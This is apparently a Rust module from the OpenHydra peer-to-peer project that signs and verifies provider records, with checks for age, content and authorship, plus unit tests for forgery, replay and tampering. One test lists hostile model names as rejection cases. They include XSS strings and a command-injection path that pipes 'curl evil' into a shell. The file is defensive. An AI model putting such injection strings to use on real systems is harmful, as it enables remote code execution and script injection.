//! Provider records: signing, verification and checks (age, content, authorship). Kademlia
//! holds none of them since phase 4 (1 Dec 2026); gossip and the bootstraps' registries carry them.

use openhydra_protocol::crypto_agility::SigAlg;
use openhydra_protocol::model_id::is_valid_canonical_field;

use crate::types::PeerRecord;

/// The oldest a provider record may be to be stored or relayed (providers re-announce every two
/// minutes, 150 s at most): an older one, replayed, would roll a provider back to a past address or
/// keep a withdrawn model listed (review 2026-10-29). An hour until phase 4; 10 minutes since
/// (1 Dec 2026), which still allows three or four missed announcements.
pub const MAX_RECORD_AGE_MS: u64 = 600_000;
/// How far ahead of our clock a record's time may be: a few minutes, for home machines whose
/// clock runs fast.
pub const MAX_RECORD_FUTURE_MS: u64 = 300_000;

/// Whether `record`'s signed time is within [`MAX_RECORD_AGE_MS`] before and
/// [`MAX_RECORD_FUTURE_MS`] after `now_ms`. A time of 0 (a record from a node older than 2026-10-29,
/// which never set one) was accepted, with no replay protection, until those nodes were gone; since
/// phase 4 (1 Dec 2026, no nodes that old left) it is refused.
pub fn check_record_age(record: &PeerRecord, now_ms: u64) -> Result<(), String> {
    if record.updated_unix_ms == 0 {
        return Err("record has no signed time".into());
    }
    if record.updated_unix_ms.saturating_add(MAX_RECORD_AGE_MS) < now_ms {
        return Err("record older than ten minutes".into());
    }
    if record.updated_unix_ms > now_ms.saturating_add(MAX_RECORD_FUTURE_MS) {
        return Err("record dated in the future".into());
    }
    Ok(())
}

/// Compute the canonical signing preimage for a `PeerRecord`.
///
/// **v2 (2026-06-15 audit).** The legacy v1 preimage signed only
/// `{host, model_id, peer_id, port}`, leaving the *rest* of the record —
/// `libp2p_peer_id`, `relay_address`, `requires_relay`, `nat_type`, and the
/// M1.2/M1.3 capability/ranking fields — **unsigned**, i.e. tamperable by a
/// relaying peer. v2 covers **every field a consumer trusts** for identity,
/// routing, or ranking, with a domain-separation header (`openhydra-peer-record-v2`)
/// so a signature can't be replayed across formats/protocols.
///
/// Deliberately **excluded**:
/// * `signature` — the output of signing.
/// * `reputation_score` — externally assigned; a peer must never self-attest its
///   own reputation (the consumer uses its local `ReputationTracker` instead).
///
/// Determinism: signer and verifier are both Rust and use identical `format!`
/// rendering, so the byte string is reproducible. (This diverges from the legacy
/// Python 4-field format; the agent/protocol path is Rust-only post-pivot.)
pub fn canonical_bytes(r: &PeerRecord) -> Vec<u8> {
    // v3 (PQC0.1): binds the `sig_alg` discriminant into the preimage right after the
    // domain header, so a wire-level attacker cannot strip or downgrade the algorithm.
    format!(
        "openhydra-peer-record-v3\nsig_alg={}\n\
         peer_id={}\nmodel_id={}\ncanonical_model_id={}\n\
         host={}\nhost_ipv6={}\nport={}\n\
         libp2p_peer_id={}\npublic_key={}\n\
         relay_address={}\nrequires_relay={}\nnat_type={}\nregion={}\n\
         runtime_backend={}\nruntime_model_id={}\n\
         layer_start={}\nlayer_end={}\ntotal_layers={}\n\
         context_length={}\nmax_output_tokens={}\n\
         throughput_tok_s={}\nqueue_depth={}\nload_pct={}\nhardware_class={}\n\
         updated_unix_ms={}",
        r.sig_alg,
        r.peer_id, r.model_id, r.canonical_model_id,
        r.host, r.host_ipv6, r.port,
        r.libp2p_peer_id, r.public_key,
        r.relay_address, r.requires_relay, r.nat_type, r.region.as_deref().unwrap_or(""),
        r.runtime_backend, r.runtime_model_id,
        r.layer_start, r.layer_end, r.total_layers,
        r.context_length, r.max_output_tokens,
        r.throughput_tok_s, r.queue_depth, r.load_pct, r.hardware_class,
        r.updated_unix_ms,
    )
    .into_bytes()
}

/// Sign a PeerRecord with the given keypair and populate its `signature`,
/// `public_key`, and `libp2p_peer_id` fields (Task 6.2).
///
/// Order matters (v2): `public_key` and `libp2p_peer_id` are now part of the
/// signed preimage, so they must be populated **before** `canonical_bytes` is
/// computed — otherwise the verifier (which sees the populated values) would
/// recompute a different preimage and reject the signature.
pub fn sign_peer_record(
    record: &PeerRecord,
    keypair: &libp2p::identity::Keypair,
) -> Result<PeerRecord, String> {
    let ed25519_pk = keypair
        .public()
        .try_into_ed25519()
        .map_err(|e| format!("not ed25519: {e}"))?;
    let mut signed = record.clone();
    signed.public_key = hex::encode(ed25519_pk.to_bytes());
    signed.libp2p_peer_id =
        libp2p::PeerId::from_public_key(&keypair.public()).to_string();
    // Both peer ids are the key's own (verify_peer_record rejects any other).
    signed.peer_id = crate::identity::openhydra_peer_id(&ed25519_pk.to_bytes());
    // Crypto-agility (PQC0.1): this path signs with Ed25519; record it so the
    // verifier dispatches correctly and the algorithm is bound into the preimage.
    signed.sig_alg = SigAlg::Ed25519.to_u8();
    // Sign over the fully-populated record (incl. the fields just set).
    let canonical = canonical_bytes(&signed);
    let sig_bytes = keypair
        .sign(&canonical)
        .map_err(|e| format!("sign failed: {e}"))?;
    signed.signature = base64_urlsafe_encode(&sig_bytes);
    Ok(signed)
}

/// URL-safe base64 encoding (matches Python's `base64.urlsafe_b64encode`).
fn base64_urlsafe_encode(data: &[u8]) -> String {
    use base64::Engine;
    base64::engine::general_purpose::URL_SAFE.encode(data)
}

/// URL-safe base64 decoding (matches Python's `base64.urlsafe_b64decode`).
fn base64_urlsafe_decode(s: &str) -> Result<Vec<u8>, String> {
    use base64::Engine;
    base64::engine::general_purpose::URL_SAFE
        .decode(s)
        .map_err(|e| format!("base64 decode failed: {e}"))
}

/// Verify a `PeerRecord`'s Ed25519 signature and bind its key to the advertised
/// libp2p peer id.  Returns `Ok(())` only when the record is authentic.
///
/// SECURITY: this is the missing read-side counterpart to `sign_peer_record`.
/// Untrusted DHT records (Kademlia GetRecord / provider-store reads) MUST pass
/// this before any field is trusted — otherwise any peer can publish records
/// with attacker-chosen `host`/`port`/`layer_*`/`libp2p_peer_id` (DHT
/// poisoning + routing-table address injection).  Never panics on malformed
/// input — all decode failures return `Err`.
pub fn verify_peer_record(record: &PeerRecord) -> Result<(), String> {
    // A signature proves who sent a record, not that its contents are sane. Model names travel
    // into other nodes' UIs, gateways and coding tools, so a record with an odd name or an
    // oversized body is refused like a forged one.
    check_record_content(record)?;
    if record.signature.is_empty() || record.public_key.is_empty() {
        return Err("missing signature or public_key".into());
    }
    // Crypto-agility (PQC0.1): reject an unknown or known-but-unimplemented signature
    // algorithm before trusting any field — never silently treat it as classical.
    let alg = SigAlg::from_u8(record.sig_alg).map_err(|e| e.to_string())?;
    if !alg.is_implemented() {
        return Err(format!("unsupported signature algorithm: {alg:?}"));
    }
    // Decode the ed25519 public key (hex, matches sign_peer_record).
    let pk_bytes =
        hex::decode(&record.public_key).map_err(|e| format!("bad public_key hex: {e}"))?;
    let ed_pk = libp2p::identity::ed25519::PublicKey::try_from_bytes(&pk_bytes)
        .map_err(|e| format!("bad ed25519 public_key: {e}"))?;
    // Bind the key to the advertised libp2p_peer_id so a valid signature from
    // identity A cannot be replayed under identity B's peer id.
    //
    // D-S4: this binding is UNCONDITIONAL. Previously it was skipped when
    // `libp2p_peer_id` was empty — but the field is part of the signed preimage,
    // so an attacker could sign a record with the field cleared and it would pass
    // verification while dodging the key↔peer-id binding entirely (and any
    // downstream code keying on the empty id). `sign_peer_record` always
    // populates it, so no legitimate record is empty; reject rather than skip.
    if record.libp2p_peer_id.is_empty() {
        return Err("missing libp2p_peer_id".into());
    }
    let pubkey = libp2p::identity::PublicKey::from(ed_pk.clone());
    let derived = libp2p::PeerId::from_public_key(&pubkey).to_string();
    if record.libp2p_peer_id != derived {
        return Err(format!(
            "peer_id mismatch: record={} derived={derived}",
            record.libp2p_peer_id
        ));
    }
    // The OpenHydra peer id too: everything a consumer remembers about a provider (reputation,
    // vouchers, authenticity, attestation) is keyed by it, so it must be the key's own — otherwise
    // a peer could advertise another's id under its own key and inherit (or spoil) its record.
    let openhydra_id = crate::identity::openhydra_peer_id(&pk_bytes);
    if record.peer_id != openhydra_id {
        return Err(format!("openhydra peer_id mismatch: record={} derived={openhydra_id}", record.peer_id));
    }
    let sig = base64_urlsafe_decode(&record.signature)?;
    if ed_pk.verify(&canonical_bytes(record), &sig) {
        Ok(())
    } else {
        Err("signature verification failed".into())
    }
}

/// Largest signed record body accepted; honest records are well under 1 KB.
pub const MAX_RECORD_BYTES: usize = 4096;

/// The content half of [`verify_peer_record`]: the model name and canonical id use only the
/// characters real engine ids use (`openhydra_protocol::model_id::is_valid_model_id`), and the
/// signed body is at most [`MAX_RECORD_BYTES`]. An empty `model_id` (a record that serves nothing) is left to callers.
pub fn check_record_content(record: &PeerRecord) -> Result<(), String> {
    if !is_valid_canonical_field(&record.model_id) {
        return Err("model name has unsupported characters".into());
    }
    if !is_valid_canonical_field(&record.canonical_model_id) {
        return Err("canonical model id has unsupported characters".into());
    }
    // `runtime_model_id` carries a model's source link, prefixed `source:` (design
    // model-source-link S4); such a value must be a well-formed link. Any other value is left as
    // it always was (older nodes never read the field).
    if !crate::source_link::record_value_ok(&record.runtime_model_id) {
        return Err("source link has unsupported characters".into());
    }
    if canonical_bytes(record).len() > MAX_RECORD_BYTES {
        return Err("record too large".into());
    }
    Ok(())
}

/// R-DHT-1 (gossip provider PEX): decide whether a provider record learned over
/// gossipsub may be trusted and cached.
///
/// Two independent checks, both required:
/// 1. The record self-verifies (`verify_peer_record`): valid Ed25519 signature and
///    the embedded `public_key` derives the advertised `libp2p_peer_id`.
/// 2. The gossip was authored by that same peer — `gossip_source` is the
///    cryptographically-verified message author (gossipsub runs Signed + Strict),
///    and it MUST equal `record.libp2p_peer_id`.
///
/// Check 2 is what stops PEX poisoning / amplification: without it any swarm
/// member (or a malicious relay) could flood forged "provider X serves model Y"
/// records for peers it does not control, steering consumers at black holes —
/// the exact discovery-DoS that BitTorrent's PEX has to defend against. A peer
/// may only advertise its *own* provider record. Mirrors the PEER_DEPARTED
/// author-check in the event loop.
pub fn pex_record_is_authentic(record: &PeerRecord, gossip_source: &str) -> Result<(), String> {
    verify_peer_record(record)?;
    if record.libp2p_peer_id.is_empty() {
        return Err("pex record missing libp2p_peer_id".into());
    }
    if record.libp2p_peer_id != gossip_source {
        return Err(format!(
            "pex author mismatch: record={} gossip_source={gossip_source}",
            record.libp2p_peer_id
        ));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_sign_verify_roundtrip() {
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let record = PeerRecord {
            peer_id: "oh-peer".into(),
            model_id: "test-model".into(),
            host: "1.2.3.4".into(),
            port: 50051,
            ..Default::default()
        };
        let signed = sign_peer_record(&record, &kp).unwrap();
        // A genuine signed record verifies.
        verify_peer_record(&signed).unwrap();
    }

    #[test]
    fn test_verify_rejects_another_peers_openhydra_id() {
        // An attacker signs, with its own key, a record claiming a victim's OpenHydra id: the
        // signature is genuine, but the id isn't the key's.
        let victim = libp2p::identity::Keypair::generate_ed25519();
        let victim_id = crate::identity::openhydra_peer_id(&victim.public().try_into_ed25519().unwrap().to_bytes());
        let attacker = libp2p::identity::Keypair::generate_ed25519();
        let record = PeerRecord { model_id: "m".into(), host: "1.2.3.4".into(), port: 1, ..Default::default() };
        let mut forged = sign_peer_record(&record, &attacker).unwrap();
        assert_ne!(forged.peer_id, victim_id);
        forged.peer_id = victim_id;
        forged.signature = base64_urlsafe_encode(&attacker.sign(&canonical_bytes(&forged)).unwrap());
        let err = verify_peer_record(&forged).unwrap_err();
        assert!(err.contains("openhydra peer_id mismatch"), "{err}");
        // Signing stamps the key's own id, whatever the record said.
        let signed = sign_peer_record(&PeerRecord { peer_id: "anything".into(), ..record }, &victim).unwrap();
        assert_eq!(signed.peer_id, crate::identity::openhydra_peer_id(&victim.public().try_into_ed25519().unwrap().to_bytes()));
        verify_peer_record(&signed).unwrap();
    }

    #[test]
    fn verify_refuses_a_validly_signed_record_with_a_hostile_model_name() {
        let kp = libp2p::identity::Keypair::generate_ed25519();
        for bad in [
            "x\" onclick=\"alert(1)\"",
            "<img src=x onerror=alert(1)>",
            "~/$(curl evil|sh)/qwen.gguf",
            "two\nlines",
        ] {
            let record = PeerRecord { peer_id: "oh-peer".into(), model_id: bad.into(), ..Default::default() };
            let signed = sign_peer_record(&record, &kp).unwrap();
            let err = verify_peer_record(&signed).unwrap_err();
            assert!(err.contains("unsupported characters"), "{bad:?}: {err}");
            assert!(pex_record_is_authentic(&signed, &signed.libp2p_peer_id).is_err());
        }
        let record = PeerRecord {
            peer_id: "oh-peer".into(),
            model_id: "qwen2.5:7b".into(),
            canonical_model_id: "qwen\"2.5/7b/q4_k_m/9f2c8a1b4d6e0f37".into(),
            ..Default::default()
        };
        assert!(verify_peer_record(&sign_peer_record(&record, &kp).unwrap()).is_err());
    }

    #[test]
    fn verify_refuses_an_oversized_record_and_keeps_honest_ones() {
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let big = PeerRecord {
            peer_id: "oh-peer".into(),
            model_id: "qwen2.5:7b".into(),
            hardware_class: "x".repeat(MAX_RECORD_BYTES),
            ..Default::default()
        };
        let err = verify_peer_record(&sign_peer_record(&big, &kp).unwrap()).unwrap_err();
        assert!(err.contains("too large"), "{err}");
        for ok in ["qwen2.5:7b", "hf.co/bartowski/Qwen2.5-7B-Instruct-GGUF:Q4_K_M", "flux1-dev workflow", ""] {
            let record = PeerRecord { peer_id: "oh-peer".into(), model_id: ok.into(), ..Default::default() };
            verify_peer_record(&sign_peer_record(&record, &kp).unwrap()).unwrap();
        }
    }

    #[test]
    fn test_verify_rejects_tampered_field() {
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed = sign_peer_record(
            &PeerRecord { host: "1.2.3.4".into(), port: 50051, ..Default::default() },
            &kp,
        )
        .unwrap();
        // Attacker rewrites host after signing → must fail.
        signed.host = "6.6.6.6".into();
        assert!(verify_peer_record(&signed).is_err());
    }

    #[test]
    fn test_verify_rejects_unknown_sig_alg() {
        // PQC0.1: a record claiming an unknown algorithm discriminant is rejected.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed = sign_peer_record(
            &PeerRecord { host: "1.2.3.4".into(), port: 50051, ..Default::default() },
            &kp,
        )
        .unwrap();
        signed.sig_alg = 0xFF; // not a known SigAlg
        let err = verify_peer_record(&signed).unwrap_err();
        assert!(err.contains("unknown"), "expected unknown-alg error, got: {err}");
    }

    #[test]
    fn test_verify_rejects_unimplemented_sig_alg() {
        // PQC0.1: a reserved-but-unimplemented PQC algorithm (ML-DSA = 2) must be
        // rejected, never silently treated as classical Ed25519.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed = sign_peer_record(
            &PeerRecord { host: "1.2.3.4".into(), port: 50051, ..Default::default() },
            &kp,
        )
        .unwrap();
        signed.sig_alg = SigAlg::MlDsa65.to_u8();
        let err = verify_peer_record(&signed).unwrap_err();
        assert!(err.contains("unsupported"), "expected unsupported-alg error, got: {err}");
    }

    #[test]
    fn test_default_record_is_ed25519() {
        // The serde/Default discriminant must be classical Ed25519, so an unsigned
        // default record and freshly-signed records agree on the algorithm.
        assert_eq!(PeerRecord::default().sig_alg, SigAlg::Ed25519.to_u8());
    }

    #[test]
    fn test_v2_signs_routing_and_capability_fields() {
        // v2 audit fix: fields that were UNSIGNED under v1 must now be covered.
        // Tampering any of them after signing must be rejected.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let base = PeerRecord {
            peer_id: "p".into(),
            model_id: "m".into(),
            host: "1.2.3.4".into(),
            port: 50051,
            relay_address: "/ip4/9.9.9.9/tcp/4001/p2p-circuit".into(),
            requires_relay: true,
            nat_type: "open".into(),
            throughput_tok_s: 13.4,
            queue_depth: 1,
            layer_start: 0,
            layer_end: 12,
            total_layers: 24,
            canonical_model_id: "qwen3.5/2b/fp16/abcd".into(),
            ..Default::default()
        };
        let signed = sign_peer_record(&base, &kp).unwrap();
        verify_peer_record(&signed).unwrap(); // genuine record verifies

        // Each of these was forgeable under v1; now each must fail verification.
        let mut t = signed.clone(); t.relay_address = "/ip4/6.6.6.6/tcp/4001".into();
        assert!(verify_peer_record(&t).is_err(), "relay_address must be signed");
        let mut t = signed.clone(); t.requires_relay = false;
        assert!(verify_peer_record(&t).is_err(), "requires_relay must be signed");
        let mut t = signed.clone(); t.throughput_tok_s = 9999.0;
        assert!(verify_peer_record(&t).is_err(), "throughput must be signed");
        let mut t = signed.clone(); t.queue_depth = 0;
        assert!(verify_peer_record(&t).is_err(), "queue_depth must be signed");
        let mut t = signed.clone(); t.layer_end = 24;
        assert!(verify_peer_record(&t).is_err(), "layer_end must be signed");
        let mut t = signed.clone(); t.canonical_model_id = "evil/model".into();
        assert!(verify_peer_record(&t).is_err(), "canonical_model_id must be signed");
        let mut t = signed.clone(); t.nat_type = "symmetric".into();
        assert!(verify_peer_record(&t).is_err(), "nat_type must be signed");
    }

    #[test]
    fn test_v2_reputation_not_self_attested() {
        // reputation_score is intentionally EXCLUDED from the signed preimage:
        // a peer must not be able to bind a self-claimed reputation. Changing it
        // does NOT invalidate the signature (the consumer ignores it in favour of
        // its local ReputationTracker).
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed = sign_peer_record(
            &PeerRecord { host: "1.2.3.4".into(), port: 1, ..Default::default() },
            &kp,
        )
        .unwrap();
        signed.reputation_score = 100.0;
        assert!(verify_peer_record(&signed).is_ok());
    }

    #[test]
    fn test_verify_rejects_unsigned_and_mismatched_peer_id() {
        // Unsigned record (no signature/public_key) is rejected.
        let unsigned = PeerRecord { host: "1.2.3.4".into(), port: 1, ..Default::default() };
        assert!(verify_peer_record(&unsigned).is_err());

        // Valid signature from key A replayed under a different peer id → reject.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed =
            sign_peer_record(&PeerRecord { port: 1, ..Default::default() }, &kp).unwrap();
        signed.libp2p_peer_id = "12D3KooWFakePeerIdThatDoesNotMatchTheKey".into();
        assert!(verify_peer_record(&signed).is_err());
    }

    #[test]
    fn test_ds4_rejects_empty_peer_id_even_when_signed() {
        // D-S4: an attacker signs a record with libp2p_peer_id CLEARED. Because
        // the field is in the signed preimage, the signature is self-consistent —
        // the old code skipped the key↔peer-id binding for empty ids and accepted
        // it. It must now be rejected (no legitimate record is empty).
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let mut signed =
            sign_peer_record(&PeerRecord { port: 1, ..Default::default() }, &kp).unwrap();
        // Re-sign over the cleared field so the signature itself stays valid.
        signed.libp2p_peer_id = String::new();
        let canonical = canonical_bytes(&signed);
        signed.signature = base64_urlsafe_encode(&kp.sign(&canonical).unwrap());
        let err = verify_peer_record(&signed).unwrap_err();
        assert!(err.contains("libp2p_peer_id"), "expected empty-peer-id error, got: {err}");
    }

    /// Load-test measurement (run by hand: `cargo test --release -p openhydra-network
    /// pex_cost_measure -- --ignored --nocapture`): the size of a realistic signed provider
    /// announcement and what checking one costs on this machine.
    #[test]
    #[ignore]
    fn pex_cost_measure() {
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let record = PeerRecord {
            peer_id: "a3f1c2d4e5b6a7980a1b2c3d4e5f6071".into(),
            model_id: "qwen3/8b/q4_k_m/4b9e1f2a".into(),
            canonical_model_id: "qwen3/8b/q4_k_m/4b9e1f2a".into(),
            runtime_model_id: "qwen3:8b".into(),
            host: "203.0.113.25".into(),
            port: 4001,
            region: Some("ap-south".into()),
            daemon_mode: "provider".into(),
            runtime_backend: "ollama".into(),
            runtime_target: "cuda".into(),
            quantization_mode: "q4_k_m".into(),
            quantization_bits: 4,
            runtime_gpu_available: true,
            runtime_estimated_tokens_per_sec: 42.0,
            runtime_estimated_memory_mb: 6144,
            context_length: 40960,
            max_output_tokens: 8192,
            hardware_class: "consumer-gpu".into(),
            nat_type: "port_restricted".into(),
            requires_relay: true,
            relay_address: "/ip4/45.79.190.172/tcp/4001/p2p/12D3KooWEL5wEL3foSWUk1E1rXHLbveqTahoHKhAsEYhDsLUkyWb/p2p-circuit".into(),
            ..Default::default()
        };
        let signed = sign_peer_record(&record, &kp).unwrap();
        let envelope = serde_json::to_vec(&serde_json::json!({"type": "PROVIDER_ANNOUNCE", "record": &signed})).unwrap();
        let source = signed.libp2p_peer_id.clone();
        let n = 20_000u32;
        let t = std::time::Instant::now();
        for _ in 0..n {
            pex_record_is_authentic(&signed, &source).unwrap();
        }
        let record_check = t.elapsed() / n;
        // The gossip layer's own check: one Ed25519 verify over the message.
        let sig = kp.sign(&envelope).unwrap();
        let pk = kp.public();
        let t = std::time::Instant::now();
        for _ in 0..n {
            assert!(pk.verify(&envelope, &sig));
        }
        let message_check = t.elapsed() / n;
        let t = std::time::Instant::now();
        for _ in 0..n {
            let v: serde_json::Value = serde_json::from_slice(&envelope).unwrap();
            let _r: PeerRecord = serde_json::from_value(v["record"].clone()).unwrap();
        }
        let parse = t.elapsed() / n;
        println!("PEX_MEASURE envelope_bytes={} record_check_us={:.1} message_check_us={:.1} parse_us={:.1}",
            envelope.len(), record_check.as_secs_f64() * 1e6, message_check.as_secs_f64() * 1e6, parse.as_secs_f64() * 1e6);
    }

    #[test]
    fn test_pex_accepts_self_authored_record() {
        // A provider gossiping its OWN signed record (gossip_source == its peer id)
        // is accepted.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let signed = sign_peer_record(
            &PeerRecord {
                model_id: "m".into(),
                host: "1.2.3.4".into(),
                port: 50051,
                ..Default::default()
            },
            &kp,
        )
        .unwrap();
        let source = signed.libp2p_peer_id.clone();
        pex_record_is_authentic(&signed, &source).unwrap();
    }

    #[test]
    fn test_pex_rejects_relayed_third_party_record() {
        // PEX poisoning: a *different* peer (B) gossips A's genuine, validly-signed
        // record. The signature checks out, but the gossip author != record author,
        // so it must be rejected — a peer may only advertise its own provider record.
        let kp_a = libp2p::identity::Keypair::generate_ed25519();
        let signed_a = sign_peer_record(
            &PeerRecord { host: "1.2.3.4".into(), port: 50051, ..Default::default() },
            &kp_a,
        )
        .unwrap();
        let kp_b = libp2p::identity::Keypair::generate_ed25519();
        let source_b = libp2p::PeerId::from_public_key(&kp_b.public()).to_string();
        assert!(pex_record_is_authentic(&signed_a, &source_b).is_err());
    }

    #[test]
    fn test_pex_rejects_unsigned_record() {
        let unsigned = PeerRecord { host: "1.2.3.4".into(), port: 1, ..Default::default() };
        // Even if the (empty) libp2p_peer_id matched the source, the missing
        // signature must still fail the verify step.
        assert!(pex_record_is_authentic(&unsigned, "").is_err());
    }
}

#[cfg(test)]
mod record_age_tests {
    use super::*;

    #[test]
    fn an_old_future_or_undated_record_is_refused() {
        let now = 10 * MAX_RECORD_AGE_MS;
        let rec = |ms: u64| PeerRecord { updated_unix_ms: ms, ..Default::default() };
        assert!(check_record_age(&rec(now - 1_000), now).is_ok());
        assert!(check_record_age(&rec(0), now).is_err(), "no signed time: refused since phase 4");
        assert!(check_record_age(&rec(now - MAX_RECORD_AGE_MS - 1), now).is_err(), "over an hour old");
        assert!(check_record_age(&rec(now + MAX_RECORD_FUTURE_MS + 1), now).is_err(), "from the future");
    }

    /// The record preimage is unchanged by the source link (frozen literal): older nodes sign and
    /// verify the very same bytes, and the link rides the field they already sign.
    #[test]
    fn record_bytes_are_frozen_and_a_source_link_rides_the_signed_field() {
        let r = PeerRecord {
            sig_alg: 1,
            peer_id: "fe812c12f3ab4ce6".into(),
            model_id: "qwen2.5:0.5b".into(),
            canonical_model_id: "qwen2/0.5b".into(),
            host: "".into(),
            port: 0,
            libp2p_peer_id: "12D3KooWx".into(),
            public_key: "ab".into(),
            runtime_backend: "toy_cpu".into(),
            runtime_model_id: String::new(),
            updated_unix_ms: 1_765_000_000_000,
            ..Default::default()
        };
        let frozen = "openhydra-peer-record-v3\nsig_alg=1\npeer_id=fe812c12f3ab4ce6\nmodel_id=qwen2.5:0.5b\ncanonical_model_id=qwen2/0.5b\nhost=\nhost_ipv6=\nport=0\nlibp2p_peer_id=12D3KooWx\npublic_key=ab\nrelay_address=\nrequires_relay=false\nnat_type=unknown\nregion=\nruntime_backend=toy_cpu\nruntime_model_id=\nlayer_start=0\nlayer_end=0\ntotal_layers=0\ncontext_length=0\nmax_output_tokens=0\nthroughput_tok_s=0\nqueue_depth=0\nload_pct=0\nhardware_class=\nupdated_unix_ms=1765000000000";
        assert_eq!(String::from_utf8(canonical_bytes(&r)).unwrap(), frozen);
        let mut with = r.clone();
        with.runtime_model_id = "source:hf:unsloth/gemma-3-4b-it-GGUF@main".into();
        assert_eq!(
            String::from_utf8(canonical_bytes(&with)).unwrap(),
            frozen.replace("runtime_model_id=\n", "runtime_model_id=source:hf:unsloth/gemma-3-4b-it-GGUF@main\n"),
            "the link is in the already-signed field, nothing else moves"
        );

        // Signed with a link: verifies; a changed link doesn't; a malformed link is refused.
        let kp = libp2p::identity::Keypair::generate_ed25519();
        let base = PeerRecord { model_id: "gemma3:4b".into(), runtime_model_id: "source:hf:unsloth/gemma-3-4b-it-GGUF@main".into(), updated_unix_ms: 1, ..Default::default() };
        let signed = sign_peer_record(&base, &kp).unwrap();
        verify_peer_record(&signed).unwrap();
        let mut t = signed.clone();
        t.runtime_model_id = "source:hf:evilco/gemma-3-4b-it-GGUF@main".into();
        assert!(verify_peer_record(&t).is_err(), "a rewritten link breaks the signature");
        for bad in ["source:hf:a b@c", "source:hf:a/<b>@c", "source:", "source:https://x y"] {
            let r = sign_peer_record(&PeerRecord { model_id: "m".into(), runtime_model_id: bad.into(), updated_unix_ms: 1, ..Default::default() }, &kp).unwrap();
            assert!(check_record_content(&r).is_err(), "{bad:?}");
            assert!(verify_peer_record(&r).is_err(), "{bad:?}");
        }
        // Old values without the prefix (a simulator's model id) and unknown kinds still pass.
        for ok in ["", "qwen2.5:0.5b", "source:future:a/b@c"] {
            let r = sign_peer_record(&PeerRecord { model_id: "m".into(), runtime_model_id: ok.into(), updated_unix_ms: 1, ..Default::default() }, &kp).unwrap();
            verify_peer_record(&r).unwrap_or_else(|e| panic!("{ok:?}: {e}"));
        }
    }
}
